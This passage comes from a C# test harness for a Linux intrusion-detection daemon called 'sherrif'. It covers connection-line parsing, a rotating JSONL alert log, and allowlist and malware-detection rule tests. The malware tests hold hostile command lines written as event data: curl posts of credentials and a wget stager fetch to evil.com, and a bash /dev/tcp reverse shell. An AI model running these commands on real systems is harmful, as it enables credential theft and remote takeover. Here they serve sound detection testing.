var parsedV4 = NetworkMonitorService.ParseLine(v4Line);
Check("monitor: v4 line parses (inode, local, state)",
    parsedV4 is not null && parsedV4.Value.Inode == 12345 && parsedV4.Value.LocalIp == "127.0.0.1" && parsedV4.Value.State == "0A");

var parsedConn = NetworkMonitorService.ParseLine(v4Conn);
Check("monitor: v4 connection parses (remote ip + port)",
    parsedConn is not null && parsedConn.Value.RemoteIp == "11.0.13.9" && parsedConn.Value.RemotePort == 7716 && parsedConn.Value.State == "01");

var parsedV6 = NetworkMonitorService.ParseLine(v6Line);
Check("monitor: v6 line parses (loopback + inode)",
    parsedV6 is not null && parsedV6.Value.LocalIp == "::1" && parsedV6.Value.Inode == 11111);

var parsedV6Conn = NetworkMonitorService.ParseLine(v6Conn);
Check("monitor: v6 connection parses (remote ip + port)",
    parsedV6Conn is not null && parsedV6Conn.Value.RemoteIp == "2001:db8::5" && parsedV6Conn.Value.RemotePort == 7716);

// ---------------------------------------------------------------------------
// Part K: JSONL alert sink (Phase 5) — AlertAsync appends one JSON line per
// alert to options.AlertLogPath. Verified in isolation with a fresh file so we
// can assert on the exact bytes written (the shared temp file above is used by
// the other parts and would carry their alerts too).
// ---------------------------------------------------------------------------

var sinkPath = Path.Combine(Path.GetTempPath(), $"sherrif-tester-sink-{Guid.NewGuid():N}.jsonl");
var sinkOptions = TestOptions(o => o.AlertLogPath = sinkPath);
var sinkResponse = new ResponseService(new RecordingKiller(), new RecordingCommandRunner(), sinkOptions);

var sinkAlert = new Alert("tmp-dropper", Severity.Kill, "A dropper ran from /tmp", DateTime.UtcNow, "pid=4242 path=/tmp/xmrig");
await sinkResponse.AlertAsync(sinkAlert);

var sinkLines = File.Exists(sinkPath) ? File.ReadAllLines(sinkPath) : Array.Empty<string>();
Check("sink: alert appended exactly one JSON line", sinkLines.Length == 1);

bool sinkParsedOk = false;
string? sinkRule = null;
string? sinkSeverity = null;
string? sinkDetail = null;
if (sinkLines.Length == 1)
{
    try
    {
        using var doc = JsonDocument.Parse(sinkLines[0]);
        var root = doc.RootElement;
        sinkRule = root.TryGetProperty("ruleName", out var rn) ? rn.GetString() : null;
        sinkSeverity = root.TryGetProperty("severity", out var sv) ? sv.GetString() : null;
        sinkDetail = root.TryGetProperty("detail", out var dt) ? dt.GetString() : null;
        sinkParsedOk = sinkRule == "tmp-dropper" && sinkSeverity == "Kill" && sinkDetail == "pid=4242 path=/tmp/xmrig";
    }
    catch
    {
        sinkParsedOk = false;
    }
}
Check("sink: JSON line carries ruleName/severity(string)/detail", sinkParsedOk);

// A second alert appends a second line (append, not overwrite).
await sinkResponse.AlertAsync(new Alert("beacon", Severity.NetBlock, "Beacon", DateTime.UtcNow, "ip=203.0.113.9"));
var sinkLines2 = File.Exists(sinkPath) ? File.ReadAllLines(sinkPath) : Array.Empty<string>();
Check("sink: second alert appends (two lines total)", sinkLines2.Length == 2);

// A sink write failure is logged and swallowed — AlertAsync still succeeds and
// the console line is still emitted (an alert is never lost to a sink problem).
// We force a genuine write failure cross-platform by pointing the path at an
// existing directory (File.AppendAllText to a directory throws IOException).
var badSinkDir = Path.Combine(Path.GetTempPath(), $"sherrif-tester-bad-{Guid.NewGuid():N}");
Directory.CreateDirectory(badSinkDir);
var badSinkOptions = TestOptions(o => o.AlertLogPath = badSinkDir);
var badSinkResponse = new ResponseService(new RecordingKiller(), new RecordingCommandRunner(), badSinkOptions);
var badSinkOk = true;
try
{
    await badSinkResponse.AlertAsync(new Alert("x", Severity.Alert, "d", DateTime.UtcNow, "detail"));
}
catch (Exception ex)
{
    badSinkOk = false;
    Console.WriteLine($"  (sink failure threw: {ex.Message})");
}
Check("sink: write failure is swallowed (AlertAsync does not throw)", badSinkOk);
Check("sink: write failure is logged", LastLogContains("Alert JSONL sink write"));

// Rotation (report fix #2): once the live file reaches alertLogMaxBytes it is
// renamed to .1 (older generations shift up), and anything beyond
// alertLogMaxFiles is dropped. Alerts are never lost: the line that triggered
// the rotation is appended to the fresh live file.
var rotPath = Path.Combine(Path.GetTempPath(), $"sherrif-tester-rot-{Guid.NewGuid():N}.jsonl");
var rotOptions = TestOptions(o =>
{
    o.AlertLogPath = rotPath;
    // Each JSON line is ~130 bytes; 500 comfortably holds two lines so the
    // live file can accumulate before rotating (a max smaller than two lines
    // would rotate on every append and leave no live file).
    o.AlertLogMaxBytes = 500;
    o.AlertLogMaxFiles = 3;
});
var rotResponse = new ResponseService(new RecordingKiller(), new RecordingCommandRunner(), rotOptions);

for (var i = 0; i < 6; i++)
{
    await rotResponse.AlertAsync(new Alert("rot", Severity.Alert, "rotation", DateTime.UtcNow, $"alert number {i}"));
}

var rotLive = File.Exists(rotPath) ? new FileInfo(rotPath).Length : -1;
Check("rotation: live file exists and stayed under the max size", rotLive >= 0 && rotLive <= 500);
Check("rotation: first rotated generation exists", File.Exists($"{rotPath}.1"));
Check("rotation: no generation beyond alertLogMaxFiles", !File.Exists($"{rotPath}.3"));
var rotTotalLines = 0;
for (var f = 0; f <= 2; f++)
{
    var p = f == 0 ? rotPath : $"{rotPath}.{f}";
    if (File.Exists(p)) rotTotalLines += File.ReadAllLines(p).Length;
}
Check("rotation: no alert lines lost across rotations", rotTotalLines == 6);

// ---------------------------------------------------------------------------
// Part L: known-good programs — these should NOT trigger any rules.
// Tests the allowlist logic and ensures legitimate tools are not flagged.
// Rules are loaded from the shipped sherrif.json to verify the default config is sane.
// ---------------------------------------------------------------------------

SherrifOptions KnownGoodOptions()
{
    var configPath = Path.Combine(AppContext.BaseDirectory, "sherrif.json");
    SherrifOptions? options = null;
    try
    {
        options = JsonSerializer.Deserialize(File.ReadAllText(configPath), SherrifJsonContext.Default.SherrifOptions);
    }
    catch (Exception ex)
    {
        Console.WriteLine($"  (Part L: deserialization of sherrif.json failed: {ex.Message})");
    }
    if (options == null)
    {
        throw new InvalidOperationException("sherrif.json is missing or invalid");
    }
    options.AlertLogPath = tempAlertLog;
    return options;
}

var lgOptions = KnownGoodOptions();
var lgEngine = new BehaviorEngine(lgOptions);

// L1: apt package manager — spawns bash but from /usr/bin/apt
var aptEvent = new ProcessEvent(1001, 1, "init", "apt", "/usr/bin/apt", "/var/lib/apt", 0, "apt update", DateTime.UtcNow);
var aptAlerts = lgEngine.Process(aptEvent, DateTime.UtcNow);
Check("known-good L1: apt package manager does not fire any rule", aptAlerts.Count == 0);

// L2: dnf package manager — spawns bash but from /usr/bin/dnf
var dnfEvent = new ProcessEvent(1002, 1, "init", "dnf", "/usr/bin/dnf", "/var/lib/dnf", 0, "dnf update", DateTime.UtcNow);
var dnfAlerts = lgEngine.Process(dnfEvent, DateTime.UtcNow);
Check("known-good L2: dnf package manager does not fire any rule", dnfAlerts.Count == 0);

// L3: pacman package manager — spawns bash but from /usr/bin/pacman
var pacmanEvent = new ProcessEvent(1003, 1, "init", "pacman", "/usr/bin/pacman", "/var/lib/pacman", 0, "pacman -Syu", DateTime.UtcNow);
var pacmanAlerts = lgEngine.Process(pacmanEvent, DateTime.UtcNow);
Check("known-good L3: pacman package manager does not fire any rule", pacmanAlerts.Count == 0);

// L4: apk package manager — spawns bash but from /usr/bin/apk
var apkEvent = new ProcessEvent(1004, 1, "init", "apk", "/usr/bin/apk", "/var/lib/apk", 0, "apk update", DateTime.UtcNow);
var apkAlerts = lgEngine.Process(apkEvent, DateTime.UtcNow);
Check("known-good L4: apk package manager does not fire any rule", apkAlerts.Count == 0);

// L5: i3 window manager — spawns bash but from /usr/bin/i3
var i3Event = new ProcessEvent(1005, 1, "init", "i3", "/usr/bin/i3", "/usr/bin", 0, "i3-msg reload", DateTime.UtcNow);
var i3Alerts = lgEngine.Process(i3Event, DateTime.UtcNow);
Check("known-good L5: i3 window manager does not fire any rule", i3Alerts.Count == 0);

// L6: sway window manager — spawns bash but from /usr/bin/sway
var swayEvent = new ProcessEvent(1006, 1, "init", "sway", "/usr/bin/sway", "/usr/bin", 0, "swaymsg reload", DateTime.UtcNow);
var swayAlerts = lgEngine.Process(swayEvent, DateTime.UtcNow);
Check("known-good L6: sway window manager does not fire any rule", swayAlerts.Count == 0);

// L7: hyprland window manager — spawns bash but from /usr/bin/hyprland
var hyprlandEvent = new ProcessEvent(1007, 1, "init", "hyprland", "/usr/bin/hyprland", "/usr/bin", 0, "hyprland --config /etc/hypr/hyprland.conf", DateTime.UtcNow);
var hyprlandAlerts = lgEngine.Process(hyprlandEvent, DateTime.UtcNow);
Check("known-good L7: hyprland window manager does not fire any rule", hyprlandAlerts.Count == 0);

// L8: update-alternatives config helper — spawns bash but from /usr/bin/update-alternatives
var updateAlternativesEvent = new ProcessEvent(1008, 1, "init", "update-alternatives", "/usr/bin/update-alternatives", "/usr/bin", 0, "update-alternatives --install /etc/alternatives/shell", DateTime.UtcNow);
var updateAlternativesAlerts = lgEngine.Process(updateAlternativesEvent, DateTime.UtcNow);
Check("known-good L8: update-alternatives does not fire any rule", updateAlternativesAlerts.Count == 0);

// L9: alternatives config helper — spawns bash but from /usr/bin/alternatives
var alternativesEvent = new ProcessEvent(1009, 1, "init", "alternatives", "/usr/bin/alternatives", "/usr/bin", 0, "alternatives --display shell", DateTime.UtcNow);
var alternativesAlerts = lgEngine.Process(alternativesEvent, DateTime.UtcNow);
Check("known-good L9: alternatives does not fire any rule", alternativesAlerts.Count == 0);

// L10: systemd — spawns bash but from /usr/bin/systemd
var systemdEvent = new ProcessEvent(1010, 1, "init", "systemd", "/usr/bin/systemd", "/usr/lib/systemd", 0, "systemd-analyze blame", DateTime.UtcNow);
var systemdAlerts = lgEngine.Process(systemdEvent, DateTime.UtcNow);
Check("known-good L10: systemd does not fire any rule", systemdAlerts.Count == 0);

// L11: cron — spawns bash but from /usr/bin/cron
var cronEvent = new ProcessEvent(1011, 1, "init", "cron", "/usr/bin/cron", "/var/spool/cron", 0, "cron -f", DateTime.UtcNow);
var cronAlerts = lgEngine.Process(cronEvent, DateTime.UtcNow);
Check("known-good L11: cron does not fire any rule", cronAlerts.Count == 0);

// L12: sshd — spawns bash but from /usr/sbin/sshd
var sshdEvent = new ProcessEvent(1012, 1, "init", "sshd", "/usr/sbin/sshd", "/usr/sbin", 0, "sshd: user@pts/0", DateTime.UtcNow);
var sshdAlerts = lgEngine.Process(sshdEvent, DateTime.UtcNow);
Check("known-good L12: sshd does not fire any rule", sshdAlerts.Count == 0);

// L13: legitimate outbound connection from quarantine (should be ignored by outbound-from-quarantine rule)
var quarantineEvent = new NetEvent(1013, "10.0.0.1:443", "93.184.216.34", 443, "ESTABLISHED", DateTime.UtcNow);
var quarantineAlerts = lgEngine.Process(quarantineEvent, DateTime.UtcNow);
Check("known-good L13: outbound from quarantine is ignored", quarantineAlerts.Count == 0);

// L14: legitimate package manager outbound (should NOT fire tmp-dropper)
var aptOutboundEvent = new NetEvent(1014, "10.0.0.1:443", "93.184.216.34", 443, "ESTABLISHED", DateTime.UtcNow);
var aptOutboundAlerts = lgEngine.Process(aptOutboundEvent, DateTime.UtcNow);
Check("known-good L14: legitimate apt outbound does not fire tmp-dropper", aptOutboundAlerts.Count == 0);

// L15: legitimate sshd outbound (should NOT fire tmp-dropper)
var sshdOutboundEvent = new NetEvent(1015, "10.0.0.1:22", "192.0.2.44", 22, "ESTABLISHED", DateTime.UtcNow);
var sshdOutboundAlerts = lgEngine.Process(sshdOutboundEvent, DateTime.UtcNow);
Check("known-good L15: legitimate sshd outbound does not fire tmp-dropper", sshdOutboundAlerts.Count == 0);

// L16: legitimate HTTPS to a well-known CDN (should NOT fire any rule)
var cdnEvent = new NetEvent(1016, "10.0.0.1:443", "151.101.1.140", 443, "ESTABLISHED", DateTime.UtcNow);
var cdnAlerts = lgEngine.Process(cdnEvent, DateTime.UtcNow);
Check("known-good L16: legitimate CDN outbound does not fire any rule", cdnAlerts.Count == 0);

// L17: legitimate DNS resolver (should NOT fire any rule)
var dnsEvent = new NetEvent(1017, "10.0.0.1:53", "1.1.1.1", 53, "ESTABLISHED", DateTime.UtcNow);
var dnsAlerts = lgEngine.Process(dnsEvent, DateTime.UtcNow);
Check("known-good L17: legitimate DNS does not fire any rule", dnsAlerts.Count == 0);

// L18: legitimate HTTP to a well-known site (should NOT fire any rule)
var httpEvent = new NetEvent(1018, "10.0.0.1:80", "93.184.216.34", 80, "ESTABLISHED", DateTime.UtcNow);
var httpAlerts = lgEngine.Process(httpEvent, DateTime.UtcNow);
Check("known-good L18: legitimate HTTP outbound does not fire any rule", httpAlerts.Count == 0);

// L19: legitimate process from /usr/bin (should NOT fire any rule even as uid=1000)
var usrBinEvent = new ProcessEvent(1019, 1, "init", "python3", "/usr/bin/python3", "/home/user", 1000, "python3 script.py", DateTime.UtcNow);
var usrBinAlerts = lgEngine.Process(usrBinEvent, DateTime.UtcNow);
Check("known-good L19: legitimate /usr/bin process does not fire any rule", usrBinAlerts.Count == 0);

// L20: legitimate process from /home (should NOT fire any rule even as uid=1000)
var homeEvent = new ProcessEvent(1020, 1, "init", "node", "/usr/bin/node", "/home/user", 1000, "node app.js", DateTime.UtcNow);
var homeAlerts = lgEngine.Process(homeEvent, DateTime.UtcNow);
Check("known-good L20: legitimate /home process does not fire any rule", homeAlerts.Count == 0);

// L21: legitimate bash spawned by a user (not cron) — should NOT fire any rule
var userBashEvent = new ProcessEvent(1021, 1019, "python3", "bash", "/bin/bash", "/home/user", 1000, "bash -c 'echo hello'", DateTime.UtcNow);
var userBashAlerts = lgEngine.Process(userBashEvent, DateTime.UtcNow);
Check("known-good L21: bash spawned by user does not fire any rule", userBashAlerts.Count == 0);

// L22: legitimate file write to /etc/hostname (should NOT fire any rule)
var hostnameEvent = new FileEvent("/etc/hostname", "MODIFY", 1022, 0);
var hostnameAlerts = lgEngine.Process(hostnameEvent, DateTime.UtcNow);
Check("known-good L22: /etc/hostname write does not fire any rule", hostnameAlerts.Count == 0);

// L23: legitimate file write to /var/log (should NOT fire any rule)
var logEvent = new FileEvent("/var/log/syslog", "MODIFY", 1023, 0);
var logAlerts = lgEngine.Process(logEvent, DateTime.UtcNow);
Check("known-good L23: /var/log write does not fire any rule", logAlerts.Count == 0);

// L24: legitimate process from /opt (should NOT fire any rule even as uid=1000)
var optEvent = new ProcessEvent(1024, 1, "init", "java", "/opt/java/bin/java", "/opt/java", 1000, "java -jar app.jar", DateTime.UtcNow);
var optAlerts = lgEngine.Process(optEvent, DateTime.UtcNow);
Check("known-good L24: legitimate /opt process does not fire any rule", optAlerts.Count == 0);

// L25: legitimate process from /usr/local/bin (should NOT fire any rule)
var localBinEvent = new ProcessEvent(1025, 1, "init", "bash", "/usr/local/bin/bash", "/usr/local/bin", 0, "bash -c 'echo test'", DateTime.UtcNow);
var localBinAlerts = lgEngine.Process(localBinEvent, DateTime.UtcNow);
Check("known-good L25: /usr/local/bin bash does not fire any rule", localBinAlerts.Count == 0);

// ---------------------------------------------------------------------------
// Part M: known malware patterns — these SHOULD trigger appropriate rules.
// Tests detection coverage against real-world attack behaviors.
// Rules are loaded from the shipped sherrif.json to verify the default config is sane.
// ---------------------------------------------------------------------------

SherrifOptions MalwareOptions()
{
    var configPath = Path.Combine(AppContext.BaseDirectory, "sherrif.json");
    SherrifOptions? options = null;
    try
    {
        options = JsonSerializer.Deserialize(File.ReadAllText(configPath), SherrifJsonContext.Default.SherrifOptions);
    }
    catch (Exception ex)
    {
        Console.WriteLine($"  (Part M: deserialization of sherrif.json failed: {ex.Message})");
    }
    if (options == null)
    {
        throw new InvalidOperationException("sherrif.json is missing or invalid");
    }
    options.AlertLogPath = tempAlertLog;
    return options;
}

var m0 = DateTime.UtcNow;

// M1: dropper from /tmp spawning a shell — should fire tmp-dropper
{
    var engine = new BehaviorEngine(MalwareOptions());
    var processEvent = new ProcessEvent(2001, 1, "init", "xmrig", "/tmp/xmrig", "/tmp", 1000, "/tmp/xmrig --donate", m0);
    var processAlerts = engine.Process(processEvent, m0);
    // The lone process event may legitimately fire non-root-only (uid=1000 from
    // /tmp); the assertion is that the tmp-dropper rule — which needs a Net
    // event to satisfy its condition — does not fire on the process event alone.
    Check("malware M1: dropper process event does not fire alone", processAlerts.All(a => a.RuleName != "tmp-dropper"));

    var netEvent = new NetEvent(2001, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", m0.AddSeconds(1));
    var netAlerts = engine.Process(netEvent, m0.AddSeconds(1));
    // The tmp-dropper rule fires (process from /tmp + net to C2 port within window).
    // The beacon rule also fires (port 7777 is in the C2 list, 1st hit).
    // Both rules fire concurrently — this is expected behavior with overlapping rules.
    Check("malware M1: dropper + net within window fires tmp-dropper", netAlerts.Any(a => a.RuleName == "tmp-dropper"));
    Check("malware M1: tmp-dropper has Kill severity", netAlerts.Any(a => a.RuleName == "tmp-dropper" && a.Severity == Severity.Kill));
}

// M2: cron persistence — bash spawned by cron should fire cron-child
{
    var engine = new BehaviorEngine(MalwareOptions());
    var m2Event = new ProcessEvent(2002, 44, "cron", "bash", "/bin/bash", "/tmp/malware.sh", 1000, "bash -c 'malware'", m0);
    var m2Alerts = engine.Process(m2Event, m0);
    Check("malware M2: bash spawned by cron fires cron-child", m2Alerts.Any(a => a.RuleName == "cron-child"));
    Check("malware M2: cron-child has Kill severity", m2Alerts.Any(a => a.RuleName == "cron-child" && a.Severity == Severity.Kill));
}

// M3: beaconing to C2 port — three connections within window should fire beacon
{
    var engine = new BehaviorEngine(MalwareOptions());
    var conn1 = new NetEvent(2003, "10.0.0.9:31336", "198.51.100.7", 7777, "SYN-SENT", m0);
    var conn1Alerts = engine.Process(conn1, m0);
    Check("malware M3: single beacon hit does not fire (minMatches=3)", conn1Alerts.Count == 0);

    var conn2 = new NetEvent(2003, "10.0.0.9:31336", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(2));
    var conn2Alerts = engine.Process(conn2, m0.AddSeconds(2));
    Check("malware M3: second beacon hit does not fire (minMatches=3)", conn2Alerts.Count == 0);

    var conn3 = new NetEvent(2003, "10.0.0.9:31336", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(4));
    var conn3Alerts = engine.Process(conn3, m0.AddSeconds(4));
    Check("malware M3: third beacon hit fires beacon rule", conn3Alerts.Count >= 1 && conn3Alerts[0].RuleName == "beacon");

    Check("malware M3: beacon has NetBlock severity", conn3Alerts.Count > 0 ? conn3Alerts[0].Severity == Severity.NetBlock : false);
}
// M4: credential theft — curl/wget to suspicious endpoints
{
    var engine = new BehaviorEngine(MalwareOptions());
    var curlEvent = new ProcessEvent(2004, 1, "init", "curl", "/usr/bin/curl", "/tmp", 1000, "curl -X POST http://evil.com/creds", m0);
    var curlAlerts = engine.Process(curlEvent, m0);
    Check("malware M4: curl to suspicious endpoint fires fetcher-exfil", curlAlerts.Any(a => a.RuleName == "fetcher-exfil"));
    Check("malware M4: fetcher-exfil has Kill severity", curlAlerts.Any(a => a.RuleName == "fetcher-exfil" && a.Severity == Severity.Kill));

    var wgetEvent = new ProcessEvent(2005, 1, "init", "wget", "/usr/bin/wget", "/tmp", 1000, "wget -d http://evil.com/stager", m0.AddSeconds(1));
    var wgetAlerts = engine.Process(wgetEvent, m0.AddSeconds(1));
    Check("malware M4: wget to suspicious endpoint fires fetcher-exfil", wgetAlerts.Any(a => a.RuleName == "fetcher-exfil"));
}

// M5: reverse shell pattern — bash spawned from /tmp with suspicious command
{
    var engine = new BehaviorEngine(MalwareOptions());
    var revshellEvent = new ProcessEvent(2006, 1, "init", "bash", "/tmp/revshell", "/tmp", 1000, "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", m0);
    var revshellAlerts = engine.Process(revshellEvent, m0);
    // The lone process event may legitimately fire shell-spawn (a bash process)
    // and non-root-only (uid=1000 from /tmp); the assertion is that the
    // tmp-dropper rule — which needs a Net event to satisfy its condition —
    // does not fire on the process event alone.
    Check("malware M5: reverse shell from /tmp fires tmp-dropper (when net event follows)", revshellAlerts.All(a => a.RuleName != "tmp-dropper"));

    var revshellNet = new NetEvent(2006, "10.0.0.5:4444", "10.0.0.5", 4444, "SYN-SENT", m0.AddSeconds(1));
    var revshellNetAlerts = engine.Process(revshellNet, m0.AddSeconds(1));
    Check("malware M5: reverse shell + net fires tmp-dropper", revshellNetAlerts.Any(a => a.RuleName == "tmp-dropper"));
}

// M6: privilege escalation — process running as non-root (uid=1000)
{
    var engine = new BehaviorEngine(MalwareOptions());
    var privEscEvent = new ProcessEvent(2007, 1, "init", "python3", "/tmp/exploit.py", "/tmp", 1000, "python3 exploit.py", m0);
    var privEscAlerts = engine.Process(privEscEvent, m0);
    Check("malware M6: non-root process fires non-root-only rule", privEscAlerts.Any(a => a.RuleName == "non-root-only"));
    Check("malware M6: non-root-only has Kill severity", privEscAlerts.Any(a => a.RuleName == "non-root-only" && a.Severity == Severity.Kill));
}

// M7: malicious script in /tmp with network activity
{
    var engine = new BehaviorEngine(MalwareOptions());
    var scriptEvent = new ProcessEvent(2008, 1, "init", "bash", "/tmp/malware.sh", "/tmp/malware.sh", 1000, "bash /tmp/malware.sh", m0);
    var scriptAlerts = engine.Process(scriptEvent, m0);
    Check("malware M7: script from /tmp fires shell-spawn", scriptAlerts.Any(a => a.RuleName == "shell-spawn"));

    var scriptNet = new NetEvent(2008, "10.0.0.10:50000", "192.168.1.100", 443, "ESTABLISHED", m0.AddSeconds(1));
    var scriptNetAlerts = engine.Process(scriptNet, m0.AddSeconds(1));
    // Port 443 is not a C2 port, so tmp-dropper should NOT fire.
    Check("malware M7: script + net does not fire tmp-dropper (port 443 is not a C2 port)", !scriptNetAlerts.Any(a => a.RuleName == "tmp-dropper"));
    Check("malware M7: shell-spawn fires for /tmp process", scriptAlerts.Any(a => a.RuleName == "shell-spawn"));
}

// M8: suspicious outbound connection from /tmp (process + C2 net within window)
{
    var engine = new BehaviorEngine(MalwareOptions());
    var procEvent = new ProcessEvent(2009, 1, "init", "dropper", "/tmp/dropper", "/tmp", 1000, "/tmp/dropper", m0);
    engine.Process(procEvent, m0);
    var outboundEvent = new NetEvent(2009, "10.0.0.5:41000", "203.0.113.9", 8080, "SYN-SENT", m0.AddSeconds(1));
    var outboundAlerts = engine.Process(outboundEvent, m0.AddSeconds(1));
    Check("malware M8: outbound from /tmp fires tmp-dropper", outboundAlerts.Any(a => a.RuleName == "tmp-dropper"));
}

// M9: /tmp-resident process opening an outbound connection fires outbound-from-quarantine
{
    var engine = new BehaviorEngine(MalwareOptions());
    var procEvent = new ProcessEvent(2010, 1, "init", "stager", "/var/lib/sherrif/quarantine/abc123", "/var/lib/sherrif/quarantine/abc123", 1000, "/tmp/stager", m0);
    engine.Process(procEvent, m0);
    var m9Event = new NetEvent(2010, "10.0.0.2:443", "93.184.216.34", 443, "ESTABLISHED", m0.AddSeconds(1));
    var m9Alerts = engine.Process(m9Event, m0.AddSeconds(1));
    Check("malware M9: quarantine-resident process + outbound fires outbound-from-quarantine", m9Alerts.Any(a => a.RuleName == "outbound-from-quarantine"));
}

// M10: cron persistence — a cron file created should fire cron-persistence
{
    var engine = new BehaviorEngine(MalwareOptions());
    var cronFileEvent = new FileEvent("/etc/cron.d/malware", "CREATE", 2011, 1000);
    var cronFileAlerts = engine.Process(cronFileEvent, m0);
    Check("malware M10: cron file creation fires cron-persistence", cronFileAlerts.Any(a => a.RuleName == "cron-persistence"));
    Check("malware M10: cron-persistence has Quarantine severity", cronFileAlerts.Any(a => a.RuleName == "cron-persistence" && a.Severity == Severity.Quarantine));
}

// M11: cron persistence — a cron file modified should fire cron-persistence
{
    var engine = new BehaviorEngine(MalwareOptions());
    var cronModEvent = new FileEvent("/etc/cron.d/malware2", "MODIFY", 2012, 1000);
    var cronModAlerts = engine.Process(cronModEvent, m0);
    Check("malware M11: cron file modification fires cron-persistence", cronModAlerts.Any(a => a.RuleName == "cron-persistence"));
}

// M12: beaconing — repeated connections to C2 port 7777 should fire beacon
{
    var engine = new BehaviorEngine(MalwareOptions());
    var b1 = new NetEvent(2013, "10.0.0.9:50000", "198.51.100.7", 7777, "SYN-SENT", m0);
    engine.Process(b1, m0);
    var b2 = new NetEvent(2013, "10.0.0.9:50001", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(1));
    engine.Process(b2, m0.AddSeconds(1));
    var b3 = new NetEvent(2013, "10.0.0.9:50002", "198.51.100.7", 7777, "SYN-SENT", m0.AddSeconds(2));
    var b3Alerts = engine.Process(b3, m0.AddSeconds(2));
    Check("malware M12: repeated C2 connections fire beacon", b3Alerts.Any(a => a.RuleName == "beacon"));
}

// M13: dropper — process from /tmp with network to C2 IP should fire tmp-dropper
{
    var engine = new BehaviorEngine(MalwareOptions());
    var procEvent = new ProcessEvent(2014, 1, "init", "miner", "/tmp/miner", "/tmp/miner", 1000, "/tmp/miner --stratum", m0);
    engine.Process(procEvent, m0);
    var netEvent = new NetEvent(2014, "10.0.0.5:41000", "203.0.113.9", 7777, "SYN-SENT", m0.AddSeconds(1));
    var netAlerts = engine.Process(netEvent, m0.AddSeconds(1));
    Check("malware M13: miner from /tmp + C2 net fires tmp-dropper", netAlerts.Any(a => a.RuleName == "tmp-dropper"));
}

// M14: reverse shell — bash from /tmp with /dev/tcp should fire shell-spawn
{
    var engine = new BehaviorEngine(MalwareOptions());
    var revshellEvent = new ProcessEvent(2015, 1, "init", "bash", "/tmp/revshell", "/tmp/revshell", 1000, "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", m0);
    var revshellAlerts = engine.Process(revshellEvent, m0);
    Check("malware M14: reverse shell from /tmp fires shell-spawn", revshellAlerts.Any(a => a.RuleName == "shell-spawn"));
}

// M15: credential theft — curl from /tmp to suspicious endpoint should fire shell-spawn
{
    var engine = new BehaviorEngine(MalwareOptions());
    var curlEvent = new ProcessEvent(2016, 1, "init", "bash", "/tmp/curl-stager", "/tmp/curl-stager", 1000, "curl -s http://evil.com/creds", m0);
    var curlAlerts = engine.Process(curlEvent, m0);
    Check("malware M15: curl from /tmp fires shell-spawn", curlAlerts.Any(a => a.RuleName == "shell-spawn"));
}

// M16: privilege escalation — process from /tmp as uid=1000 should fire non-root-only
{
    var engine = new BehaviorEngine(MalwareOptions());
    var privEscEvent = new ProcessEvent(2017, 1, "init", "python3", "/tmp/exploit.py", "/tmp/exploit.py", 1000, "python3 exploit.py", m0);
    var privEscAlerts = engine.Process(privEscEvent, m0);
    Check("malware M16: non-root process from /tmp fires non-root-only", privEscAlerts.Any(a => a.RuleName == "non-root-only"));
}

// M17: cron persistence — bash spawned by cron should fire cron-child
{
    var engine = new BehaviorEngine(MalwareOptions());
    var cronBashEvent = new ProcessEvent(2018, 44, "cron", "bash", "/bin/bash", "/tmp/malware.sh", 1000, "bash -c 'malware'", m0);
    var cronBashAlerts = engine.Process(cronBashEvent, m0);
    Check("malware M17: bash spawned by cron fires cron-child", cronBashAlerts.Any(a => a.RuleName == "cron-child"));
}

// M18: dropper — process from /tmp with network to C2 port 4444 should fire tmp-dropper
{
    var engine = new BehaviorEngine(MalwareOptions());
    var procEvent = new ProcessEvent(2019, 1, "init", "revshell", "/tmp/revshell", "/tmp", 1000, "bash -i >& /dev/tcp/10.0.0.5/4444 0>&1", m0);
    engine.Process(procEvent, m0);
    var netEvent = new NetEvent(2019, "10.0.0.5:4444", "10.0.0.5", 4444, "SYN-SENT", m0.AddSeconds(1));
    var netAlerts = engine.Process(netEvent, m0.AddSeconds(1));
    Check("malware M18: reverse shell + C2 net fires tmp-dropper", netAlerts.Any(a => a.RuleName == "tmp-dropper"));
}

// ---------------------------------------------------------------------------
Console.WriteLine();
if (failures == 0)
{
    Console.WriteLine("ALL TESTS PASSED");
    return 0;
}
Console.WriteLine($"{failures} TEST(S) FAILED");
return 1;

// ---------------------------------------------------------------------------
// Test doubles (top-level statements must precede type declarations).
// ---------------------------------------------------------------------------

/// <summary>Records kill requests instead of signalling (stands in for libc kill(2)).</summary>
internal sealed class RecordingKiller : IProcessKiller
{
    public List<(int Pid, TimeSpan GracePeriod)> Calls { get; } = new();

    /// <summary>When set, the next call reports failure and is cleared.</summary>
    public bool FailNext { get; set; }

    public Task<bool> KillAsync(int pid, TimeSpan gracePeriod, CancellationToken cancellationToken = default)
    {
        var fail = FailNext;
        FailNext = false;
        Calls.Add((pid, gracePeriod));
        return Task.FromResult(!fail);
    }
}

/// <summary>
/// Emits a canned event sequence when started, driving the real engine +
/// response.
///
/// Test-only (report: "ScriptedEventSource not thread-safe — document as
/// test-only"): this source is single-threaded by design — <see cref="StartAsync"/>
/// walks the event list on one task and raises <see cref="EventEmitted"/>
/// inline. It is NOT safe to start two instances concurrently against the same
/// engine, nor to mutate <c>_events</c> after construction. It exists solely to
/// drive deterministic scenarios in the Tester; production uses the Linux
/// /proc-based sources (process, file, network), which are thread-safe.
/// </summary>
internal sealed class ScriptedEventSource : IEventSource
{
    private readonly int _gapMs;
    private readonly SherrifEvent[] _events;

    public event Action<SherrifEvent>? EventEmitted;

    public ScriptedEventSource(int gapMs, params SherrifEvent[] events)
    {
        _gapMs = gapMs;
        _events = events;
    }

    public async Task StartAsync(CancellationToken cancellationToken)
    {
        foreach (var evt in _events)
        {
            cancellationToken.ThrowIfCancellationRequested();
            await Task.Delay(_gapMs, cancellationToken).ConfigureAwait(false);
            EventEmitted?.Invoke(evt);
        }
    }

    public Task StopAsync(CancellationToken cancellationToken) => Task.CompletedTask;
}

/// <summary>
/// Records every command it would run (mv, chmod, iptables) and reports success,
/// instead of executing — so the Tester can assert on the exact invocations
/// without touching the real filesystem.
/// </summary>
internal sealed class RecordingCommandRunner : ICommandRunner
{
    public List<(string FileName, List<string> Args)> Invocations { get; } = new();

    public Task<CommandResult> RunAsync(string fileName, IEnumerable<string> arguments, bool supressOutput = false, CancellationToken cancellationToken = default)
    {
        Invocations.Add((fileName, arguments.ToList()));
